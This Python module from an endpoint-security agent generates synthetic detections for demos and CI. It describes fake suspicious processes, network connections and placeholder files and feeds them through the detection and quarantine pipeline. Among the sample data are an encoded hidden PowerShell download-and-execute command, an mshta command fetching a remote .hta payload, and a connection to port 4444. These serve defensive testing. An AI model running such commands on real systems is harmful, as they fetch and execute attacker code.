"""Synthetic data for the demo and verification runs.

Nothing here runs in normal operation. It exists so the pipeline (detector ->
store -> warning -> quarantine -> sync queue -> UI) can be exercised end to
end on any machine, including CI without Windows.
"""
from __future__ import annotations

import os
import time
from typing import Any, Dict, List

from .models import Detection, FileInfo, NetConn, ProcessInfo
from .detectors import check_connection, check_file, check_process


def sample_processes() -> List[ProcessInfo]:
    return [
        ProcessInfo(pid=4011, name="svchost.exe", exe_path=r"C:\Users\Public\svchost.exe",
                    cmdline=r"C:\Users\Public\svchost.exe -k netsvcs", parent_pid=1200),
        ProcessInfo(pid=4022, name="powershell.exe",
                    exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    cmdline="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
                    parent_pid=880),
        ProcessInfo(pid=4033, name="invoice_2026.exe", exe_path=r"C:\Users\Ibrahim\AppData\Local\Temp\invoice_2026.exe",
                    cmdline="invoice_2026.exe", parent_pid=3900),
        ProcessInfo(pid=4044, name="mshta.exe", exe_path=r"C:\Windows\System32\mshta.exe",
                    cmdline='mshta.exe "http://198.51.100.7/payload.hta"', parent_pid=4022),
    ]


def sample_connections() -> List[NetConn]:
    return [
        NetConn(pid=4033, proto="TCP", remote_host="203.0.113.44", remote_port=4444,
                state="ESTABLISHED", process_name="invoice_2026.exe",
                process_path=r"C:\Users\Ibrahim\AppData\Local\Temp\invoice_2026.exe"),
        NetConn(pid=4044, proto="TCP", remote_host="198.51.100.7", remote_port=8081,
                state="ESTABLISHED", process_name="mshta.exe",
                process_path=r"C:\Windows\System32\mshta.exe"),
    ]


def make_demo_files(root: str) -> List[FileInfo]:
    """Create harmless stand-in files that look dangerous by name only."""
    downloads = os.path.join(root, "Downloads")
    os.makedirs(downloads, exist_ok=True)
    names = [
        ("invoice-2026.pdf.exe", b"MZ fake demo payload, not executable code\n"),
        ("setup_update.bat", b"@echo off\nrem demo file created by the Thertix agent demo\n"),
        ("salaries.xlsm", b"demo macro document placeholder\n"),
    ]
    out: List[FileInfo] = []
    for name, payload in names:
        path = os.path.join(downloads, name)
        with open(path, "wb") as fh:
            fh.write(payload)
        stat = os.stat(path)
        out.append(FileInfo(path=path, name=name, ext=os.path.splitext(name)[1].lower(),
                            size=stat.st_size, created_at=stat.st_ctime, modified_at=stat.st_mtime,
                            origin="browser"))
    return out


def collect(cfg: Dict[str, Any], root: str) -> List[Detection]:
    detections: List[Detection] = []
    procs = sample_processes()
    for proc in procs:
        detections.extend(check_process(proc, cfg))
    by_pid = {p.pid: p for p in procs}
    for conn in sample_connections():
        detections.extend(check_connection(conn, by_pid.get(conn.pid), cfg))
    for info in make_demo_files(root):
        detections.extend(check_file(info, cfg, browser_running=True))
    return detections


def seed(agent, cfg: Dict[str, Any], root: str) -> Dict[str, Any]:
    """Run the demo detections through the real pipeline."""
    detections = collect(cfg, root)
    events = agent.handle_detections(detections, quarantine_files=True)
    # A couple of older, already acknowledged events so the UI has history.
    old = Detection(rule_id="file_macro_document", severity="low",
                    subject="old-report.docm", detail=r"C:\Users\Ibrahim\Downloads\old-report.docm")
    events.extend(agent.handle_detections([old], quarantine_files=False))
    return {
        "detections": len(detections),
        "events": len(events),
        "quarantined": sum(1 for e in events if e.get("quarantined")),
    }
